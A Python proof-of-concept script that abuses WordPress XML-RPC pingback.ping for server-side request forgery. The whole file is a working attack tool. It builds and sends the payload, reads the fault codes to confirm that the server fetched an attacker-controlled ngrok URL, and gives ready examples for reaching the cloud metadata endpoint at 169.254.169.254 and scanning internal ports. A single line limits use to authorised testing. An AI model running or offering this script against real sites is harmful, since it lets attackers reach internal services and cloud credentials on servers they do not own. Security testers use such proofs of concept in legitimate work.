#!/usr/bin/env python3
"""
WordPress XML-RPC Pingback SSRF PoC
Abuses pingback.ping to force the server to make an outbound HTTP request
to an attacker-controlled URL (ngrok). Confirms blind SSRF / internal port reachability.
Use only against systems you own or have written permission to test.

Usage:
  python xml_ssrf.py --xmlrpc https://target.com/xmlrpc.php \
                     --ngrok  https://abc123.ngrok.io \
                     --post   https://target.com/?p=1

How it works:
  pingback.ping(sourceURI, targetURI)
    - sourceURI : URL the WP server will fetch (your ngrok / internal IP)
    - targetURI : must be a valid post/page URL on the target (so WP accepts the call)
  Watch your ngrok web UI or `ngrok http 80` terminal for the incoming GET request.

SSRF pivot — to probe internal hosts replace --ngrok with an internal address:
  --ngrok http://169.254.169.254/latest/meta-data/   (AWS metadata)
  --ngrok http://127.0.0.1:8080/                      (localhost port scan)
"""

import argparse
import sys
import xml.etree.ElementTree as ET
import requests


def build_payload(source_uri: str, target_uri: str) -> str:
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param><value><string>{source_uri}</string></value></param>
    <param><value><string>{target_uri}</string></value></param>
  </params>
</methodCall>"""


def parse_response(xml_text: str) -> dict:
    result = {"type": "unknown", "raw": xml_text}
    try:
        root = ET.fromstring(xml_text)
        fault = root.find(".//member[name='faultCode']")
        if fault is not None:
            code_el = root.find(".//member[name='faultCode']/value/int")
            msg_el  = root.find(".//member[name='faultString']/value/string")
            result["type"]    = "fault"
            result["code"]    = code_el.text if code_el is not None else "?"
            result["message"] = msg_el.text  if msg_el  is not None else "?"
        else:
            val = root.find(".//params/param/value")
            result["type"]  = "success"
            result["value"] = ET.tostring(val, encoding="unicode") if val is not None else ""
    except ET.ParseError:
        result["type"] = "parse_error"
    return result


# WordPress pingback fault codes reference
FAULT_HINTS = {
    "0":    "pingback.ping disabled or generic error",
    "16":   "sourceURI is not a valid URL the server could fetch — SSRF may be blocked or ngrok unreachable",
    "17":   "sourceURI does not contain a link to targetURI — server DID fetch your ngrok but found no backlink",
    "32":   "targetURI does not exist — use a real post URL",
    "33":   "targetURI is already pingbacked",
    "48":   "pingback already registered",
    "49":   "access denied",
}


def run(xmlrpc_url: str, source_uri: str, target_uri: str, timeout: int) -> None:
    print(f"[*] XMLRPC endpoint : {xmlrpc_url}")
    print(f"[*] Source URI      : {source_uri}  ← server will HTTP GET this")
    print(f"[*] Target URI      : {target_uri}  ← must be a valid WP post")
    print(f"[*] Sending pingback.ping ...\n")

    headers = {"Content-Type": "application/xml", "User-Agent": "WordPress/6.5; https://example.com.br"}
    payload = build_payload(source_uri, target_uri)

    try:
        resp = requests.post(xmlrpc_url, data=payload, headers=headers, timeout=timeout)
    except requests.ConnectionError as e:
        print(f"[!] Connection error: {e}")
        sys.exit(1)
    except requests.Timeout:
        print(f"[!] Request timed out after {timeout}s")
        sys.exit(1)

    print(f"[*] HTTP {resp.status_code}  ({len(resp.content)} bytes)\n")

    parsed = parse_response(resp.text)

    if parsed["type"] == "fault":
        code = parsed["code"]
        msg  = parsed["message"]
        hint = FAULT_HINTS.get(code, "")
        print(f"[!] Fault {code}: {msg}")
        if hint:
            print(f"    Hint : {hint}")

        # Fault 17 is the best outcome — server fetched our URL but found no link
        if code == "17":
            print("\n[+] SSRF CONFIRMED — server fetched your sourceURI (fault 17 = link not found after fetch)")
        elif code == "16":
            print("\n[~] Server could not reach sourceURI — try a reachable ngrok URL first to confirm")

    elif parsed["type"] == "success":
        print(f"[+] Pingback accepted (success response)")
        print(f"    Value : {parsed['value']}")
        from urllib.parse import urlparse as _urlparse
        _path = "redbelt"
        print("\n[+] Check your ngrok listener for the incoming GET request")
        print(f"    e.g.: 22:28:23.171 CEST  GET {_path}")

    else:
        print(f"[?] Unexpected response:\n{resp.text[:500]}")

    print(f"\n[*] Raw response:\n{resp.text}")


def main():
    parser = argparse.ArgumentParser(
        description="WordPress XML-RPC Pingback SSRF PoC",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Confirm outbound SSRF via ngrok
  python xml_ssrf.py \\
    --xmlrpc https://target.com/xmlrpc.php \\
    --ngrok  https://abc123.ngrok.io \\
    --post   https://target.com/?p=1

  # Probe internal metadata service
  python xml_ssrf.py \\
    --xmlrpc https://target.com/xmlrpc.php \\
    --ngrok  http://169.254.169.254/latest/meta-data/ \\
    --post   https://target.com/?p=1

  # Internal port scan (change port each run)
  python xml_ssrf.py \\
    --xmlrpc https://target.com/xmlrpc.php \\
    --ngrok  http://127.0.0.1:6379/ \\
    --post   https://target.com/?p=1
        """,
    )
    parser.add_argument("--xmlrpc",   required=True,  help="Target xmlrpc.php URL")
    parser.add_argument("--ngrok",    required=True,  help="Your ngrok URL (or internal IP to probe)")
    parser.add_argument("--post",     required=True,  help="Valid post/page URL on the target WordPress site")
    parser.add_argument("--timeout",  type=int, default=30, help="Request timeout in seconds (default: 30)")

    args = parser.parse_args()
    run(args.xmlrpc, args.ngrok, args.post, args.timeout)


if __name__ == "__main__":
    main()
